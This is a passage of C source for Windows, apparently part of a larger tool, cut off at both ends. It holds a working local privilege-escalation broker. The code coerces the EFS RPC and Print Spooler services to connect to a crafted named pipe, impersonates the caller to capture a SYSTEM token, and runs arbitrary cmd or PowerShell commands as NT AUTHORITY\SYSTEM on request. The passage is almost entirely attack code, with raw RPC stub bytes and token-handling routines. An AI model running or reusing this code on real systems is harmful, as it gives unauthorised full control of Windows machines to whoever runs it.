            0x0a,0x00,0x06,0x06,0x08,0x08,0x08,0x36,0x5c,0x5b,0x12,0x00,0xe2,0xff,0x21,0x03,
            0x00,0x00,0x19,0x00,0x08,0x00,0x01,0x00,0xff,0xff,0xff,0xff,0x00,0x00,0x4c,0x00,
            0xda,0xff,0x5c,0x5b,0x1a,0x03,0x18,0x00,0x00,0x00,0x08,0x00,0x08,0x08,0x08,0x40,
            0x36,0x5b,0x12,0x00,0xda,0xff,0x00
        };
#else
        static const BYTE spool_open_proc[] = {
            0x00,0x48,0x00,0x00,0x00,0x00,0x01,0x00,0x18,0x00,0x31,0x04,0x00,0x00,0x00,0x5c,
            0x08,0x00,0x40,0x00,0x46,0x06,0x08,0x05,0x00,0x00,0x01,0x00,0x00,0x00,0x0b,0x00,
            0x00,0x00,0x02,0x00,0x10,0x01,0x04,0x00,0x0a,0x00,0x0b,0x00,0x08,0x00,0x02,0x00,
            0x0b,0x01,0x0c,0x00,0x1e,0x00,0x48,0x00,0x10,0x00,0x08,0x00,0x70,0x00,0x14,0x00,
            0x08,0x00
        };
        static const BYTE spool_find_proc[] = {
            0x00,0x48,0x00,0x00,0x00,0x00,0x41,0x00,0x1c,0x00,0x30,0x40,0x00,0x00,0x00,0x00,
            0x3c,0x00,0x08,0x00,0x46,0x07,0x08,0x05,0x00,0x00,0x01,0x00,0x00,0x00,0x08,0x00,
            0x00,0x00,0x3a,0x00,0x48,0x00,0x04,0x00,0x08,0x00,0x48,0x00,0x08,0x00,0x08,0x00,
            0x0b,0x00,0x0c,0x00,0x02,0x00,0x48,0x00,0x10,0x00,0x08,0x00,0x0b,0x00,0x14,0x00,
            0x3e,0x00,0x70,0x00,0x18,0x00,0x08,0x00
        };
        static const BYTE spool_type_fmt[] = {
            0x00,0x00,0x12,0x08,0x25,0x5c,0x11,0x04,0x02,0x00,0x30,0xa0,0x00,0x00,0x11,0x00,
            0x0e,0x00,0x1b,0x00,0x01,0x00,0x19,0x00,0x00,0x00,0x01,0x00,0x01,0x5b,0x16,0x03,
            0x08,0x00,0x4b,0x5c,0x46,0x5c,0x04,0x00,0x04,0x00,0x12,0x00,0xe6,0xff,0x5b,0x08,
            0x08,0x5b,0x11,0x04,0x02,0x00,0x30,0xe1,0x00,0x00,0x30,0x41,0x00,0x00,0x12,0x00,
            0x48,0x00,0x1b,0x01,0x02,0x00,0x19,0x00,0x0c,0x00,0x01,0x00,0x06,0x5b,0x16,0x03,
            0x14,0x00,0x4b,0x5c,0x46,0x5c,0x10,0x00,0x10,0x00,0x12,0x00,0xe6,0xff,0x5b,0x06,
            0x06,0x08,0x08,0x08,0x08,0x5b,0x1b,0x03,0x14,0x00,0x19,0x00,0x08,0x00,0x01,0x00,
            0x4b,0x5c,0x48,0x49,0x14,0x00,0x00,0x00,0x01,0x00,0x10,0x00,0x10,0x00,0x12,0x00,
            0xc2,0xff,0x5b,0x4c,0x00,0xc9,0xff,0x5b,0x16,0x03,0x10,0x00,0x4b,0x5c,0x46,0x5c,
            0x0c,0x00,0x0c,0x00,0x12,0x00,0xd0,0xff,0x5b,0x08,0x08,0x08,0x08,0x5b,0x00
        };
#endif
        hlp_midl_stub_desc_t stub;
        ZeroMemory(&stub, sizeof(stub));
        stub.RpcInterfaceInformation = &iface;
        stub.Allocate = (PVOID)(uintptr_t)rpc_alloc;
        stub.Free = (PVOID)(uintptr_t)rpc_free;
        stub.GenericBindingRoutinePairs = &gbp;
        stub.FormatTypes = spool_type_fmt;
        stub.CheckBounds = 1;
        stub.Version = 0x50002u;
        stub.MidlVersion = 0x8000253;
        stub.CommFaultOffsets = &cfo;
        stub.Flags = 1u;

        struct { int Size; PVOID DevMode; } dmc = { 0, NULL };
        PVOID hPrinter = NULL;
        WCHAR printer_name[140];
        _snwprintf(printer_name, 140, L"\\\\%ls", ctx->machine);
        int st = (int)(intptr_t)g_api.NdrClientCall2(
            &stub, (PVOID)spool_open_proc, printer_name, &hPrinter, NULL, &dmc, (int)0);
        if (st == 0 && hPrinter) {
            (void)g_api.NdrClientCall2(
                &stub, (PVOID)spool_find_proc, hPrinter, (DWORD)0x00000100u, (DWORD)0u, ctx->param, (DWORD)0u, NULL);
        } else {
            ctx->status = st;
            snprintf(ctx->err, sizeof(ctx->err), "RpcOpenPrinter failed (%d)", st);
        }
    }

    if (veh) RemoveVectoredExceptionHandler(veh);
    g_rpc_tid = 0;
    return 0;
}

static HANDLE create_pipe_and_wait_system_token(
    const WCHAR *pipe_name,
    rpc_trigger_ctx_t *trig_ctx,
    DWORD timeout_ms,
    char *out_err_code,
    char *out_err_msg,
    size_t err_cap) {
    if (!g_api.ConvertStringSecurityDescriptorToSecurityDescriptorW ||
        !g_api.ImpersonateNamedPipeClient || !g_api.OpenThreadToken ||
        !g_api.DuplicateTokenEx || !g_api.RevertToSelf) {
        snprintf(out_err_code, err_cap, "chain_failed");
        snprintf(out_err_msg, err_cap, "advapi32 security APIs unavailable");
        return NULL;
    }

    HANDLE proc_tok = NULL;
    char user_sid[128] = {0};
    if (g_api.OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &proc_tok)) {
        (void)get_token_user_sid_utf8(proc_tok, user_sid, sizeof(user_sid));
        CloseHandle(proc_tok);
    }
    WCHAR *w_user_sid = utf8_to_wide(user_sid[0] ? user_sid : "WD", NULL);
    WCHAR sddl[256];
    _snwprintf(sddl, 256, L"D:P(A;;GA;;;SY)(A;;GA;;;%ls)", w_user_sid ? w_user_sid : L"WD");
    if (w_user_sid) HeapFree(GetProcessHeap(), 0, w_user_sid);

    PSECURITY_DESCRIPTOR sd = NULL;
    ULONG sd_sz = 0;
    if (!g_api.ConvertStringSecurityDescriptorToSecurityDescriptorW(sddl, 1u, &sd, &sd_sz)) {
        snprintf(out_err_code, err_cap, "chain_failed");
        snprintf(out_err_msg, err_cap, "ConvertStringSecurityDescriptor failed");
        return NULL;
    }
    SECURITY_ATTRIBUTES sa;
    ZeroMemory(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = sd;

    HANDLE pipe = CreateNamedPipeW(
        pipe_name,
        PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
        PIPE_TYPE_BYTE | PIPE_WAIT,
        1u, 4096u, 4096u, 0u, &sa);
    LocalFree(sd);
    if (pipe == INVALID_HANDLE_VALUE || !pipe) {
        snprintf(out_err_code, err_cap, "chain_failed");
        snprintf(out_err_msg, err_cap, "CreateNamedPipeW failed (%lu)", GetLastError());
        return NULL;
    }

    HANDLE evt = CreateEventW(NULL, TRUE, FALSE, NULL);
    OVERLAPPED ov;
    ZeroMemory(&ov, sizeof(ov));
    ov.hEvent = evt;
    BOOL connected = ConnectNamedPipe(pipe, &ov);
    DWORD gle = GetLastError();
    if (!connected && gle == ERROR_PIPE_CONNECTED) {
        connected = TRUE;
        SetEvent(evt);
    } else if (!connected && gle != ERROR_IO_PENDING) {
        CloseHandle(evt);
        CloseHandle(pipe);
        snprintf(out_err_code, err_cap, "chain_failed");
        snprintf(out_err_msg, err_cap, "ConnectNamedPipe failed (%lu)", gle);
        return NULL;
    }

    HANDLE th = CreateThread(NULL, 0, rpc_trigger_thread, trig_ctx, 0, NULL);
    DWORD wait_ms = timeout_ms > 6000u ? 6000u : timeout_ms;
    DWORD wr = WaitForSingleObject(evt, wait_ms);
    if (wr != WAIT_OBJECT_0) {
        CancelIoEx(pipe, &ov);
        if (th) { WaitForSingleObject(th, 800); CloseHandle(th); }
        CloseHandle(evt);
        CloseHandle(pipe);
        snprintf(out_err_code, err_cap, "elevation_timeout");
        if (trig_ctx->err[0] != '\0') {
            snprintf(out_err_msg, err_cap, "%s", trig_ctx->err);
        } else if (g_rpc_seh_code != 0) {
            snprintf(out_err_msg, err_cap, "RPC trigger raised 0x%08lx", (unsigned long)g_rpc_seh_code);
        } else {
            snprintf(out_err_msg, err_cap, "named pipe connection timed out");
        }
        return NULL;
    }

    if (th) { WaitForSingleObject(th, 500); CloseHandle(th); }
    CloseHandle(evt);

    HANDLE primary = NULL;
    if (g_api.ImpersonateNamedPipeClient(pipe)) {
        HANDLE thread_tok = NULL;
        if (g_api.OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, TRUE, &thread_tok)) {
            if (!g_api.DuplicateTokenEx(thread_tok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &primary)) {
                primary = NULL;
            }
            CloseHandle(thread_tok);
        }
        g_api.RevertToSelf();
    }
    CloseHandle(pipe);

    if (!primary) {
        snprintf(out_err_code, err_cap, "no_impersonation_privilege");
        snprintf(out_err_msg, err_cap, "named pipe impersonation/duplication failed");
        return NULL;
    }
    if (!is_system_primary_token(primary)) {
        CloseHandle(primary);
        snprintf(out_err_code, err_cap, "token_stale");
        snprintf(out_err_msg, err_cap, "impersonated token is not SYSTEM");
        return NULL;
    }
    return primary;
}

static void broker_exec_with_token(
    HANDLE cap_token,
    const char *cmd,
    const char *cwd,
    const char *shell,
    DWORD timeout_ms,
    broker_msg_t *resp) {
    uint64_t t0 = now_tick_ms();
    if (!cmd || cmd[0] == '\0') {
        broker_msg_put_str(resp, "ok", "0");
        broker_msg_put_str(resp, "error_code", "invalid_command");
        broker_msg_put_str(resp, "error_message", "command is required");
        return;
    }

    HANDLE exec_tok = NULL;
    if (!g_api.DuplicateTokenEx ||
        !g_api.DuplicateTokenEx(cap_token, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &exec_tok)) {
        broker_msg_put_str(resp, "ok", "0");
        broker_msg_put_str(resp, "error_code", "token_stale");
        broker_msg_put_str(resp, "error_message", "DuplicateTokenEx failed");
        return;
    }

    (void)enable_privilege("SeImpersonatePrivilege");
    (void)enable_privilege("SeAssignPrimaryTokenPrivilege");
    (void)enable_privilege("SeIncreaseQuotaPrivilege");

    WCHAR sysdir[MAX_PATH];
    if (!GetSystemDirectoryW(sysdir, MAX_PATH)) wcscpy(sysdir, L"C:\\Windows\\System32");

    WCHAR app_path[MAX_PATH];
    WCHAR *wcmdline = NULL;
    const char *eff_shell = (shell && strcmp(shell, "powershell") == 0) ? "powershell" : "cmd";
    if (strcmp(eff_shell, "powershell") == 0) {
        _snwprintf(app_path, MAX_PATH, L"%ls\\WindowsPowerShell\\v1.0\\powershell.exe", sysdir);
        WCHAR *wcmd_arg = utf8_to_wide(cmd, NULL);
        size_t clen = wcslen(app_path) + (wcmd_arg ? wcslen(wcmd_arg) : 0) + 64u;
        wcmdline = (WCHAR *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, clen * sizeof(WCHAR));
        if (wcmdline) {
            _snwprintf(wcmdline, clen, L"\"%ls\" -NoProfile -NonInteractive -Command %ls",
                       app_path, wcmd_arg ? wcmd_arg : L"");
        }
        if (wcmd_arg) HeapFree(GetProcessHeap(), 0, wcmd_arg);
    } else {
        _snwprintf(app_path, MAX_PATH, L"%ls\\cmd.exe", sysdir);
        WCHAR *wcmd_arg = utf8_to_wide(cmd, NULL);
        size_t clen = wcslen(app_path) + (wcmd_arg ? wcslen(wcmd_arg) : 0) + 32u;
        wcmdline = (WCHAR *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, clen * sizeof(WCHAR));
        if (wcmdline) {
            _snwprintf(wcmdline, clen, L"\"%ls\" /d /c %ls", app_path, wcmd_arg ? wcmd_arg : L"");
        }
        if (wcmd_arg) HeapFree(GetProcessHeap(), 0, wcmd_arg);
    }

    WCHAR *wcwd = (cwd && cwd[0] != '\0') ? utf8_to_wide(cwd, NULL) : NULL;
    SECURITY_ATTRIBUTES sa;
    ZeroMemory(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;

    HANDLE in_r = NULL, in_w = NULL, out_r = NULL, out_w = NULL, err_r = NULL, err_w = NULL;
    if (!CreatePipe(&in_r, &in_w, &sa, 0) ||
        !CreatePipe(&out_r, &out_w, &sa, 0) ||
        !CreatePipe(&err_r, &err_w, &sa, 0)) {
        if (in_r) CloseHandle(in_r);
        if (in_w) CloseHandle(in_w);
        if (out_r) CloseHandle(out_r);
        if (out_w) CloseHandle(out_w);
        if (err_r) CloseHandle(err_r);
        if (err_w) CloseHandle(err_w);
        if (wcmdline) HeapFree(GetProcessHeap(), 0, wcmdline);
        if (wcwd) HeapFree(GetProcessHeap(), 0, wcwd);
        CloseHandle(exec_tok);
        broker_msg_put_str(resp, "ok", "0");
        broker_msg_put_str(resp, "error_code", "exec_failed");
        broker_msg_put_str(resp, "error_message", "CreatePipe failed");
        return;
    }
    SetHandleInformation(in_w, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(out_r, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(err_r, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW si;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = in_r;
    si.hStdOutput = out_w;
    si.hStdError = err_w;

    PROCESS_INFORMATION pi;
    ZeroMemory(&pi, sizeof(pi));
    const char *backend = "";
    DWORD err1 = 0, err2 = 0;
    BOOL ok = FALSE;
    if (g_api.CreateProcessWithTokenW) {
        ok = g_api.CreateProcessWithTokenW(
            exec_tok, 0, app_path, wcmdline, CREATE_NO_WINDOW | CREATE_SUSPENDED,
            NULL, wcwd, &si, &pi);
        if (ok) backend = "CreateProcessWithTokenW";
        else err1 = GetLastError();
    }
    if (!ok && g_api.CreateProcessAsUserW) {
        ok = g_api.CreateProcessAsUserW(
            exec_tok, app_path, wcmdline, NULL, NULL, TRUE, CREATE_NO_WINDOW | CREATE_SUSPENDED,
            NULL, wcwd, &si, &pi);
        if (ok) backend = "CreateProcessAsUserW";
        else err2 = GetLastError();
    }

    CloseHandle(in_r);
    CloseHandle(out_w);
    CloseHandle(err_w);
    CloseHandle(in_w);
    if (wcmdline) HeapFree(GetProcessHeap(), 0, wcmdline);
    if (wcwd) HeapFree(GetProcessHeap(), 0, wcwd);
    CloseHandle(exec_tok);

    if (!ok) {
        CloseHandle(out_r);
        CloseHandle(err_r);
        char emsg[160];
        snprintf(emsg, sizeof(emsg), "create elevated process failed: WithToken=%lu AsUser=%lu", err1, err2);
        broker_msg_put_str(resp, "ok", "0");
        broker_msg_put_str(resp, "error_code", "exec_failed");
        broker_msg_put_str(resp, "error_message", emsg);
        broker_msg_put_str(resp, "exit_code", "-1");
        broker_msg_put_i64(resp, "duration_ms", (int64_t)(now_tick_ms() - t0));
        return;
    }

    HANDLE job = CreateJobObjectA(NULL, NULL);
    if (job) {
        JOBOBJECT_EXTENDED_LIMIT_INFORMATION jeli;
        ZeroMemory(&jeli, sizeof(jeli));
        jeli.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
        if (SetInformationJobObject(job, JobObjectExtendedLimitInformation, &jeli, sizeof(jeli))) {
            (void)AssignProcessToJobObject(job, pi.hProcess);
        }
    }
    ResumeThread(pi.hThread);
    CloseHandle(pi.hThread);

    uint8_t *out_buf = (uint8_t *)malloc(256u * 1024u);
    uint8_t *err_buf = (uint8_t *)malloc(128u * 1024u);
    uint32_t out_len = 0, err_len = 0;
    int truncated = 0;

    DWORD wr = WaitForSingleObject(pi.hProcess, timeout_ms);
    int timed_out = (wr == WAIT_TIMEOUT);
    if (timed_out) {
        if (job) TerminateJobObject(job, 124);
        else TerminateProcess(pi.hProcess, 124);
        WaitForSingleObject(pi.hProcess, 1000);
    }

    uint8_t chunk[4096];
    DWORD got = 0;
    while (out_buf && ReadFile(out_r, chunk, sizeof(chunk), &got, NULL) && got > 0) {
        uint32_t rem = 256u * 1024u - out_len;
        uint32_t cp = got < rem ? got : rem;
        if (cp > 0) { memcpy(out_buf + out_len, chunk, cp); out_len += cp; }
        if (got > rem) truncated = 1;
    }
    while (err_buf && ReadFile(err_r, chunk, sizeof(chunk), &got, NULL) && got > 0) {
        uint32_t rem = 128u * 1024u - err_len;
        uint32_t cp = got < rem ? got : rem;
        if (cp > 0) { memcpy(err_buf + err_len, chunk, cp); err_len += cp; }
        if (got > rem) truncated = 1;
    }

    DWORD exit_code = 0;
    (void)GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(out_r);
    CloseHandle(err_r);
    CloseHandle(pi.hProcess);
    if (job) CloseHandle(job);

    broker_msg_put_str(resp, "ok", timed_out ? "0" : "1");
    if (timed_out) {
        broker_msg_put_str(resp, "error_code", "exec_timeout");
        broker_msg_put_str(resp, "error_message", "elevated command timed out");
        broker_msg_put_str(resp, "exit_code", "124");
    } else {
        broker_msg_put_i64(resp, "exit_code", (int64_t)(int32_t)exit_code);
    }
    broker_msg_put(resp, "stdout", out_buf, out_len);
    broker_msg_put(resp, "stderr", err_buf, err_len);
    broker_msg_put_str(resp, "cwd", cwd ? cwd : "");
    broker_msg_put_str(resp, "shell", eff_shell);
    broker_msg_put_str(resp, "backend", backend);
    broker_msg_put_str(resp, "timed_out", timed_out ? "1" : "0");
    broker_msg_put_str(resp, "truncated", truncated ? "1" : "0");
    broker_msg_put_i64(resp, "duration_ms", (int64_t)(now_tick_ms() - t0));

    free(out_buf);
    free(err_buf);
}

static int run_priv_broker(void) {
    init_win_apis();

    HANDLE active_token = NULL;
    char cap_id[32] = {0};
    char technique[32] = {0};
    uint64_t idle_timeout_ms = 15u * 60u * 1000u;
    uint64_t last_active = now_tick_ms();
    uint32_t nonce = GetCurrentProcessId() ^ (uint32_t)GetTickCount();

    for (;;) {
        uint8_t req_type = 0;
        uint32_t seq = 0;
        broker_msg_t req;
        int rrc = broker_read_req(&req_type, &seq, &req);
        if (rrc != 0) {
            broker_msg_free(&req);
            break;
        }

        if (active_token && idle_timeout_ms > 0 && (now_tick_ms() - last_active) > idle_timeout_ms) {
            CloseHandle(active_token);
            active_token = NULL;
            cap_id[0] = '\0';
            technique[0] = '\0';
        }

        broker_msg_t resp;
        ZeroMemory(&resp, sizeof(resp));

        if (req_type == HLP_BROKER_REQ_SHUTDOWN) {
            if (active_token) {
                CloseHandle(active_token);
                active_token = NULL;
            }
            broker_msg_put_str(&resp, "ok", "1");
            broker_msg_put_str(&resp, "status", "none");
            broker_write_resp(req_type, seq, &resp);
            broker_msg_free(&resp);
            broker_msg_free(&req);
            break;
        } else if (req_type == HLP_BROKER_REQ_ELEVATE) {
            if (active_token) {
                broker_msg_put_str(&resp, "ok", "0");
                broker_msg_put_str(&resp, "error_code", "already_elevated");
                broker_msg_put_str(&resp, "error_message", "an active elevated capability already exists");
            } else {
                const char *chain_id = broker_msg_get_str(&req, "chain_id", "");
                DWORD timeout_ms = (DWORD)atoi(broker_msg_get_str(&req, "timeout_ms", "6500"));
                if (timeout_ms < 500u) timeout_ms = 500u;
                if (timeout_ms > 7500u) timeout_ms = 7500u;
                const char *idle_str = broker_msg_get_str(&req, "idle_timeout_ms", "");
                if (idle_str[0] != '\0') {
                    long iv = atol(idle_str);
                    if (iv > 0) idle_timeout_ms = (uint64_t)iv;
                }

                if (!enable_privilege("SeImpersonatePrivilege")) {
                    broker_msg_put_str(&resp, "ok", "0");
                    broker_msg_put_str(&resp, "error_code", "no_impersonation_privilege");
                    broker_msg_put_str(&resp, "error_message", "SeImpersonatePrivilege is unavailable");
                } else if (strcmp(chain_id, "priv.chain.efs") == 0) {
                    nonce = nonce * 1664525u + 1013904223u;
                    char uid_hex[16];
                    snprintf(uid_hex, sizeof(uid_hex), "%08x%04x", nonce, (unsigned)(GetTickCount() & 0xffffu));
                    WCHAR pipe_name[128];
                    _snwprintf(pipe_name, 128, L"\\\\.\\pipe\\%hs\\pipe\\srvsvc", uid_hex);

                    rpc_trigger_ctx_t ctx;
                    ZeroMemory(&ctx, sizeof(ctx));
                    ctx.mode = 0;
                    _snwprintf(ctx.param, 512, L"\\\\localhost/PIPE/%hs/\\%hs\\%hs", uid_hex, uid_hex, uid_hex);

                    char ec[128] = {0}, em[256] = {0};
                    HANDLE tok = create_pipe_and_wait_system_token(pipe_name, &ctx, timeout_ms, ec, em, sizeof(em));
                    if (!tok) {
                        /* Fallback to EfsRpcOpenFileRaw */
                        ZeroMemory(&ctx, sizeof(ctx));
                        ctx.mode = 1;
                        _snwprintf(ctx.param, 512, L"\\\\localhost/PIPE/%hs/\\%hs\\%hs", uid_hex, uid_hex, uid_hex);
                        tok = create_pipe_and_wait_system_token(pipe_name, &ctx, timeout_ms, ec, em, sizeof(em));
                    }
                    if (!tok) {
                        broker_msg_put_str(&resp, "ok", "0");
                        broker_msg_put_str(&resp, "error_code", strcmp(ec, "elevation_timeout") == 0 ? "efsrpc_unavailable" : ec);
                        broker_msg_put_str(&resp, "error_message", em[0] ? em : "efsrpc elevation failed");
                    } else {
                        active_token = tok;
                        snprintf(cap_id, sizeof(cap_id), "%08x%08x", nonce, (unsigned)GetCurrentProcessId());
                        snprintf(technique, sizeof(technique), "efsrpc");
                        last_active = now_tick_ms();
                        broker_msg_put_str(&resp, "ok", "1");
                        broker_msg_put_str(&resp, "capability_id", cap_id);
                        broker_msg_put_str(&resp, "identity", "NT AUTHORITY\\SYSTEM");
                        broker_msg_put_str(&resp, "scope", "host");
                        broker_msg_put_str(&resp, "technique", technique);
                        broker_msg_put_str(&resp, "executor_kind", "windows_token");
                        broker_msg_put_str(&resp, "status", "elevated");
                        broker_msg_put_i64(&resp, "idle_timeout_ms", (int64_t)idle_timeout_ms);
                        broker_msg_put_i64(&resp, "idle_expires_at", idle_timeout_ms > 0 ? (now_unix_ms() + (int64_t)idle_timeout_ms) : 0);
                    }
                } else if (strcmp(chain_id, "priv.chain.print") == 0) {
                    if (!is_spooler_running()) {
                        broker_msg_put_str(&resp, "ok", "0");
                        broker_msg_put_str(&resp, "error_code", "spooler_stopped");
                        broker_msg_put_str(&resp, "error_message", "Print Spooler service is not running");
                    } else {
                        nonce = nonce * 1664525u + 1013904223u;
                        char uid_hex[16];
                        snprintf(uid_hex, sizeof(uid_hex), "%08x%04x", nonce, (unsigned)(GetTickCount() & 0xffffu));
                        WCHAR pipe_name[128];
                        _snwprintf(pipe_name, 128, L"\\\\.\\pipe\\%hs\\pipe\\spoolss", uid_hex);

                        rpc_trigger_ctx_t ctx;
                        ZeroMemory(&ctx, sizeof(ctx));
                        ctx.mode = 2;
                        DWORD mlen = 128;
                        if (!GetComputerNameW(ctx.machine, &mlen) || ctx.machine[0] == L'\0') {
                            wcscpy(ctx.machine, L"localhost");
                        }
                        _snwprintf(ctx.param, 512, L"\\\\%ls/pipe/%hs", ctx.machine, uid_hex);

                        char ec[128] = {0}, em[256] = {0};
                        HANDLE tok = create_pipe_and_wait_system_token(pipe_name, &ctx, timeout_ms, ec, em, sizeof(em));
                        if (!tok) {
                            broker_msg_put_str(&resp, "ok", "0");
                            broker_msg_put_str(&resp, "error_code", ec[0] ? ec : "elevation_timeout");
                            broker_msg_put_str(&resp, "error_message", em[0] ? em : "printspoofer elevation failed");
                        } else {
                            active_token = tok;
                            snprintf(cap_id, sizeof(cap_id), "%08x%08x", nonce, (unsigned)GetCurrentProcessId());
                            snprintf(technique, sizeof(technique), "printspooler");
                            last_active = now_tick_ms();
                            broker_msg_put_str(&resp, "ok", "1");
                            broker_msg_put_str(&resp, "capability_id", cap_id);
                            broker_msg_put_str(&resp, "identity", "NT AUTHORITY\\SYSTEM");
                            broker_msg_put_str(&resp, "scope", "host");
                            broker_msg_put_str(&resp, "technique", technique);
                            broker_msg_put_str(&resp, "executor_kind", "windows_token");
                            broker_msg_put_str(&resp, "status", "elevated");
                            broker_msg_put_i64(&resp, "idle_timeout_ms", (int64_t)idle_timeout_ms);
                            broker_msg_put_i64(&resp, "idle_expires_at", idle_timeout_ms > 0 ? (now_unix_ms() + (int64_t)idle_timeout_ms) : 0);
                        }
                    }
                } else if (strcmp(chain_id, "priv.chain.appx") == 0) {
                    broker_msg_put_str(&resp, "ok", "0");
                    broker_msg_put_str(&resp, "error_code", "chain_failed");
                    broker_msg_put_str(&resp, "error_message", "appxrpc requires CLR/AppxCatalog fallback on this host");
                } else {
                    broker_msg_put_str(&resp, "ok", "0");
                    broker_msg_put_str(&resp, "error_code", "invalid_argument");
                    broker_msg_put_str(&resp, "error_message", "unknown privilege chain");
                }
            }
        } else if (req_type == HLP_BROKER_REQ_STATUS) {
            const char *want_cap = broker_msg_get_str(&req, "capability_id", "");
            if (!active_token) {
                if (want_cap[0] != '\0') {
                    broker_msg_put_str(&resp, "ok", "0");
                    broker_msg_put_str(&resp, "error_code", "capability_expired");
                    broker_msg_put_str(&resp, "error_message", "capability does not exist");
                    broker_msg_put_str(&resp, "status", "expired");
                    broker_msg_put_str(&resp, "valid", "0");
                } else {
                    broker_msg_put_str(&resp, "ok", "1");
                    broker_msg_put_str(&resp, "status", "none");
                    broker_msg_put_str(&resp, "valid", "0");
                }
            } else if (want_cap[0] != '\0' && strcmp(want_cap, cap_id) != 0) {
                broker_msg_put_str(&resp, "ok", "0");
                broker_msg_put_str(&resp, "error_code", "capability_expired");
                broker_msg_put_str(&resp, "error_message", "capability does not exist");
                broker_msg_put_str(&resp, "status", "expired");
                broker_msg_put_str(&resp, "valid", "0");
            } else if (!is_system_primary_token(active_token)) {
                CloseHandle(active_token);
                active_token = NULL;
                cap_id[0] = '\0';
                broker_msg_put_str(&resp, "ok", "0");
                broker_msg_put_str(&resp, "error_code", "token_stale");
                broker_msg_put_str(&resp, "error_message", "elevated token is no longer valid");
                broker_msg_put_str(&resp, "status", "expired");
                broker_msg_put_str(&resp, "valid", "0");
            } else {
                last_active = now_tick_ms();
                broker_msg_put_str(&resp, "ok", "1");
                broker_msg_put_str(&resp, "status", "elevated");
                broker_msg_put_str(&resp, "valid", "1");
                broker_msg_put_str(&resp, "capability_id", cap_id);
                broker_msg_put_str(&resp, "identity", "NT AUTHORITY\\SYSTEM");
                broker_msg_put_str(&resp, "scope", "host");
                broker_msg_put_str(&resp, "technique", technique);
                broker_msg_put_str(&resp, "executor_kind", "windows_token");
                broker_msg_put_i64(&resp, "idle_timeout_ms", (int64_t)idle_timeout_ms);
                broker_msg_put_i64(&resp, "idle_expires_at", idle_timeout_ms > 0 ? (now_unix_ms() + (int64_t)idle_timeout_ms) : 0);
            }
        } else if (req_type == HLP_BROKER_REQ_EXEC) {
            const char *want_cap = broker_msg_get_str(&req, "capability_id", "");
            if (!active_token || (want_cap[0] != '\0' && strcmp(want_cap, cap_id) != 0)) {
                broker_msg_put_str(&resp, "ok", "0");
                broker_msg_put_str(&resp, "error_code", "capability_expired");
                broker_msg_put_str(&resp, "error_message", "capability does not exist");
            } else if (!is_system_primary_token(active_token)) {
                CloseHandle(active_token);
                active_token = NULL;
                cap_id[0] = '\0';
                broker_msg_put_str(&resp, "ok", "0");
                broker_msg_put_str(&resp, "error_code", "token_stale");
                broker_msg_put_str(&resp, "error_message", "elevated token is stale");
            } else {
                last_active = now_tick_ms();
                const char *cmd = broker_msg_get_str(&req, "cmd", "");
                const char *cwd = broker_msg_get_str(&req, "cwd", "");
                const char *shell = broker_msg_get_str(&req, "shell", "auto");
                DWORD tms = (DWORD)atoi(broker_msg_get_str(&req, "timeout_ms", "10000"));
                if (tms < 500u) tms = 500u;
                if (tms > 25000u) tms = 25000u;
                broker_exec_with_token(active_token, cmd, cwd, shell, tms, &resp);
            }
        } else if (req_type == HLP_BROKER_REQ_UNELEVATE) {
            int rel = 0;
            if (active_token) {
                CloseHandle(active_token);
                active_token = NULL;
                cap_id[0] = '\0';
                technique[0] = '\0';
                rel = 1;
            }
            broker_msg_put_str(&resp, "ok", "1");
            broker_msg_put_str(&resp, "status", "none");
            broker_msg_put_i64(&resp, "released", rel);
        } else {
            broker_msg_put_str(&resp, "ok", "0");
            broker_msg_put_str(&resp, "error_code", "invalid_action");
            broker_msg_put_str(&resp, "error_message", "unknown broker request");
        }

        broker_write_resp(req_type, seq, &resp);
        broker_msg_free(&resp);
        broker_msg_free(&req);
    }

    if (active_token) {
        CloseHandle(active_token);
    }
    return 0;
}

/* ---------- Main Entrypoint ---------- */

int main(void) {
    _setmode(_fileno(stdin), _O_BINARY);
    _setmode(_fileno(stdout), _O_BINARY);
    _setmode(_fileno(stderr), _O_BINARY);

    HANDLE job = CreateJobObjectA(NULL, NULL);
    if (job) {
        JOBOBJECT_EXTENDED_LIMIT_INFORMATION jeli;
        ZeroMemory(&jeli, sizeof(jeli));
        jeli.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
        if (SetInformationJobObject(job, JobObjectExtendedLimitInformation, &jeli, sizeof(jeli))) {
            (void)AssignProcessToJobObject(job, GetCurrentProcess());
        }
    }

    uint8_t hbuf[HLP_HEADER_SIZE];
    if (read_exact(hbuf, sizeof(hbuf)) != 0) {
        fprintf(stderr, "HLP_ERR:bad_frame:truncated stdin header\n");
        return HLP_EXIT_BAD_FRAME;
    }
    hlp_header_t hdr;
    int prc = hlp_parse_header(hbuf, &hdr);
    if (prc != 0) {
        fprintf(stderr, "HLP_ERR:bad_frame:invalid helper header (%d)\n", prc);
        return HLP_EXIT_BAD_FRAME;
    }

    if (hdr.version == HLP_VERSION_2) {
        uint8_t ext[HLP_V2_EXT_SIZE];
        if (read_exact(ext, sizeof(ext)) != 0) {
            fprintf(stderr, "HLP_ERR:bad_frame:truncated v2 extension header\n");
            return HLP_EXIT_BAD_FRAME;
        }
        int erc = hlp_parse_v2_ext(ext, &hdr);
        if (erc != 0) {
            fprintf(stderr, "HLP_ERR:bad_frame:invalid v2 extension header (%d)\n", erc);
            return HLP_EXIT_BAD_FRAME;
        }
    }

    if (hdr.mode == HLP_MODE_PROBE) {
        return run_probe();
    }
